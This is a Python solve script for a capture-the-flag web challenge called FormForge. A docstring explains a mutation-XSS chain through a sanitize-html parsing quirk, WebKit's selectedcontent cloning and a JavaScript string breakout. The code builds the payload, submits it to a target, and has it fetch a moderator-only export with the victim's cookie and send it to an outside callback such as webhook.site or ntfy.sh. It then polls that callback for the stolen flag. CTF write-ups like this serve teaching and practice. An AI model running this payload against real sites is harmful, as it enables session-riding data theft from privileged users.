#!/usr/bin/env python3
"""FormForge - BackdoorCTF 2026 (Web)

Flag: flag{f0rmf0rge_s3l3ct3dc0nt3nt_mXSS}

Chain:
  1. sanitize-html 2.17.5 passes the text of an allowed <style> tag to the
     output verbatim.  htmlparser2 only closes <style> at the exact string
     "</style>", while an HTML5 browser also closes it at "</style/>".
     Putting the payload inside <style>x</style/>... </style> therefore
     makes the sanitizer emit arbitrary tags and attributes unchanged.
  2. preview.js parses the markup in a <template>, removes only direct
     "svg > script" children, re-parses the serialized template content
     into #preview, sweeps framing elements and installs a MutationObserver.
  3. WebKit's <selectedcontent> updates synchronously when the second parse
     connects it.  It deep-clones the selected <option>'s direct children.
     In WebKit r2388 (pinned by Playwright 1.65.1) there is no script or
     frame filter there.  Cloning <svg><g><script href=...> creates a fresh
     SVGScriptElement with parserInserted=false, so connecting it prepares
     and runs the script.  The <g> wrapper only keeps the script away from
     preview.js's direct "svg > script" strip.
  4. Its href is the same-origin gadget /static/js/telemetry.js?page=...
     The server escapes only '"' in the query, so a value beginning with
     \"; turns into \\"; in the JS source and breaks out of the string.
  5. The injected JS fetches /moderator/export with the moderator's cookie
     (allowed by connect-src 'self') and navigates to the callback with the
     flag in the query.  Top-level navigation is not restricted by the CSP.

Usage:
  python3 solve.py --ntfy-topic <topic>
  python3 solve.py --webhook-token <webhook.site-token>
  python3 solve.py --callback https://collector.example/ --no-poll
  python3 solve.py --target http://127.0.0.1:3999 --listen 4001
"""
import argparse
import http.server
import json
import re
import ssl
import subprocess
import sys
import threading
import time
import urllib.parse
import urllib.request

DEFAULT_TARGET = "http://136.71.2.216:6011"
FLAG_RE = re.compile(r"flag\{[^}\r\n]+\}")


def build_payload(callback: str) -> str:
    cb = callback.replace("\\", "\\\\").replace("'", "\\'")
    js = (
        "fetch('/moderator/export').then(r=>r.text()).then(f=>{"
        f"location='{cb}?f='+encodeURIComponent(f)"
        "})"
    )
    # The raw query value starts with backslash + double quote.  The server
    # turns the quote into \" so the generated JS sees \\"; and exits the
    # string literal.
    page_param = '\\";' + js + ";//"
    telemetry = "/static/js/telemetry.js?page=" + urllib.parse.quote(page_param, safe="")
    return (
        "<style>x</style/>"
        "<select><button><selectedcontent></selectedcontent></button>"
        f'<option><svg><g><script href="{telemetry}"></script></g></svg></option>'
        "</select></style>"
    )


def http_post(url: str, body: bytes, content_type: str | None = None):
    headers = {"Connection": "close"}
    if content_type:
        headers["Content-Type"] = content_type
    req = urllib.request.Request(url, data=body, headers=headers, method="POST")
    with urllib.request.urlopen(req, timeout=20) as resp:
        return resp.status, resp.read().decode("utf-8", "replace")


def submit(target: str, payload: str):
    body = urllib.parse.urlencode({"markup": payload}).encode()
    status, text = http_post(target + "/api/forms", body, "application/x-www-form-urlencoded")
    info = json.loads(text)
    form_id = info["id"]
    status2, report_text = http_post(f"{target}/forms/{form_id}/report", b"")
    return form_id, status, status2, report_text


def curl_run(args, timeout=25):
    cmd = ["curl", "-sS", "--max-time", str(timeout)] + list(args)
    return subprocess.run(cmd, capture_output=True, text=True, timeout=timeout + 5)


def doh_a(host: str) -> str | None:
    url = f"https://cloudflare-dns.com/dns-query?name={host}&type=A"
    p = curl_run(["-H", "accept: application/dns-json", url])
    if p.returncode != 0:
        return None
    try:
        answers = json.loads(p.stdout).get("Answer", [])
    except Exception:
        return None
    for ans in answers:
        if ans.get("type") == 1 and ans.get("data"):
            return ans["data"]
    return None


def webhook_requests(token: str):
    url = f"https://webhook.site/token/{token}/requests?sorting=newest"
    p = curl_run([url])
    if p.returncode != 0:
        # Some local DNS resolvers return a wrong address for webhook.site.
        # Resolve through DoH and retry curl pinned to the real IP.
        ip = doh_a("webhook.site")
        if not ip:
            raise RuntimeError(f"curl failed and DoH gave no answer: {p.stderr.strip()}")
        p = curl_run(["--resolve", f"webhook.site:443:{ip}", url])
        if p.returncode != 0:
            raise RuntimeError(f"curl failed: {p.stderr.strip()}")
    return json.loads(p.stdout)


def first_value(value):
    if isinstance(value, list):
        return value[0] if value else ""
    return value or ""


def ntfy_messages(topic: str, insecure: bool = False):
    """Read the cached ntfy.sh messages for a topic (newline-delimited JSON)."""
    url = f"https://ntfy.sh/{topic}/json?poll=1"
    ctx = ssl._create_unverified_context() if insecure else None
    req = urllib.request.Request(url, headers={"User-Agent": "formforge-solve"})
    with urllib.request.urlopen(req, timeout=20, context=ctx) as resp:
        body = resp.read().decode("utf-8", "replace")
    out = []
    for line in body.splitlines():
        line = line.strip()
        if not line:
            continue
        try:
            out.append(json.loads(line))
        except Exception:
            pass
    return out


def wait_for_ntfy(topic: str, baseline: set, timeout: float, insecure: bool = False):
    deadline = time.time() + timeout
    last_error = None
    while time.time() < deadline:
        try:
            for item in ntfy_messages(topic, insecure):
                if item.get("id") in baseline:
                    continue
                if item.get("event") not in (None, "message"):
                    continue
                msg = item.get("message") or ""
                if FLAG_RE.search(msg):
                    return item, msg
        except Exception as exc:
            last_error = exc
        time.sleep(1.5)
    if last_error:
        print(f"[!] last poll error: {last_error}")
    return None, None


class LocalCollector(http.server.ThreadingHTTPServer):
    allow_reuse_address = True

    def __init__(self, addr, handler):
        super().__init__(addr, handler)
        self.hits = []
        self.event = threading.Event()


class CollectorHandler(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        self.server.hits.append(
            {"path": self.path, "ua": self.headers.get("User-Agent", "")}
        )
        self.server.event.set()
        self.send_response(200)
        self.send_header("Content-Type", "text/plain")
        self.end_headers()
        self.wfile.write(b"ok")

    def log_message(self, fmt, *args):
        pass


def wait_for_local_hit(server: LocalCollector, timeout: float):
    deadline = time.time() + timeout
    while time.time() < deadline:
        if server.event.wait(0.5):
            server.event.clear()
            if server.hits:
                return server.hits.pop(0)
    return None


def wait_for_webhook(token: str, baseline: set, timeout: float):
    deadline = time.time() + timeout
    last_error = None
    while time.time() < deadline:
        try:
            data = webhook_requests(token)
            for item in data.get("data", []):
                if item.get("uuid") in baseline:
                    continue
                query = item.get("query") or {}
                flag_val = first_value(query.get("f"))
                if flag_val:
                    return item, flag_val
        except Exception as exc:
            last_error = exc
        time.sleep(1.5)
    if last_error:
        print(f"[!] last poll error: {last_error}")
    return None, None


def main():
    ap = argparse.ArgumentParser(description="FormForge exploit")
    ap.add_argument("--target", default=DEFAULT_TARGET, help="challenge base URL")
    ap.add_argument("--callback", help="public callback base URL (must not end in ?f=)")
    ap.add_argument("--ntfy-topic", help="ntfy.sh topic; callback is https://ntfy.sh/<topic>/publish?message= and is polled")
    ap.add_argument("--webhook-token", help="webhook.site token; enables polling")
    ap.add_argument("--listen", type=int, metavar="PORT", help="run local callback listener")
    ap.add_argument("--no-poll", action="store_true", help="do not wait for callback")
    ap.add_argument("--insecure", action="store_true", help="skip TLS verification (local MITM proxy)")
    ap.add_argument("--timeout", type=float, default=45.0)
    args = ap.parse_args()

    target = args.target.rstrip("/")
    callback = args.callback
    collector = None
    baseline = set()

    if args.listen:
        if args.webhook_token or args.ntfy_topic:
            ap.error("use either --listen, --webhook-token or --ntfy-topic, not more than one")
        collector = LocalCollector(("127.0.0.1", args.listen), CollectorHandler)
        threading.Thread(target=collector.serve_forever, daemon=True).start()
        if not callback:
            callback = f"http://127.0.0.1:{args.listen}/"
    if args.ntfy_topic:
        if args.webhook_token:
            ap.error("use either --ntfy-topic or --webhook-token, not both")
        if not callback:
            callback = f"https://ntfy.sh/{args.ntfy_topic}/publish?message="
        try:
            baseline = {m.get("id") for m in ntfy_messages(args.ntfy_topic, args.insecure)}
            print(f"[*] ntfy baseline: {len(baseline)} existing message(s)")
        except Exception as exc:
            print(f"[!] baseline poll failed: {exc}")
    if args.webhook_token:
        if not callback:
            callback = f"https://webhook.site/{args.webhook_token}/"
        try:
            baseline = {
                item.get("uuid")
                for item in webhook_requests(args.webhook_token).get("data", [])
            }
            print(f"[*] webhook baseline: {len(baseline)} existing request(s)")
        except Exception as exc:
            print(f"[!] baseline poll failed: {exc}")
    if not callback:
        ap.error("provide --callback, --webhook-token, or --listen")

    payload = build_payload(callback.rstrip("/"))
    print(f"[*] target         : {target}")
    print(f"[*] callback       : {callback.rstrip('/')}")
    print(f"[*] payload length : {len(payload)} bytes")

    form_id, status, report_status, report_text = submit(target, payload)
    print(f"[*] POST /api/forms -> {status}, id={form_id}")
    print(f"[*] POST /forms/{form_id}/report -> {report_status} {report_text.strip()}")

    if args.no_poll:
        print("[*] payload delivered; inspect the callback log for ?f=flag{...}")
        return

    print(f"[*] waiting up to {args.timeout:.0f}s for the moderator bot...")
    hit = None
    flag_text = None
    if collector:
        hit = wait_for_local_hit(collector, args.timeout)
        if hit:
            query = urllib.parse.urlparse(hit["path"]).query
            flag_text = first_value(urllib.parse.parse_qs(query).get("f"))
            print(f"[+] callback hit from 127.0.0.1: {hit['path']}")
            print(f"[+] user-agent: {hit['ua']}")
    elif args.ntfy_topic:
        item, flag_text = wait_for_ntfy(args.ntfy_topic, baseline, args.timeout, args.insecure)
        if item:
            print(f"[+] callback hit via ntfy.sh topic {args.ntfy_topic}")
            print(f"[+] message: {item.get('message', '')}")
    elif args.webhook_token:
        item, flag_text = wait_for_webhook(args.webhook_token, baseline, args.timeout)
        if item:
            print(f"[+] callback hit from {item.get('ip', '?')} ({item.get('country', '?')})")
            print(f"[+] user-agent: {(item.get('headers') or {}).get('user-agent', ['?'])[0]}")
            print(f"[+] method {item.get('method')} {item.get('url', '')}")
    else:
        print("[*] external callback configured without --webhook-token;")
        print("    poll your collector for the request with ?f=flag{...} and rerun with")
        print("    --webhook-token to automate webhook.site polling.")
    if collector:
        collector.shutdown()

    if not flag_text:
        raise SystemExit("[-] no callback received before timeout")
    m = FLAG_RE.search(flag_text)
    if not m:
        raise SystemExit(f"[-] callback did not contain a flag: {flag_text!r}")
    print(f"[+] raw callback f: {flag_text}")
    print(f"FLAG: {m.group(0)}")


if __name__ == "__main__":
    main()
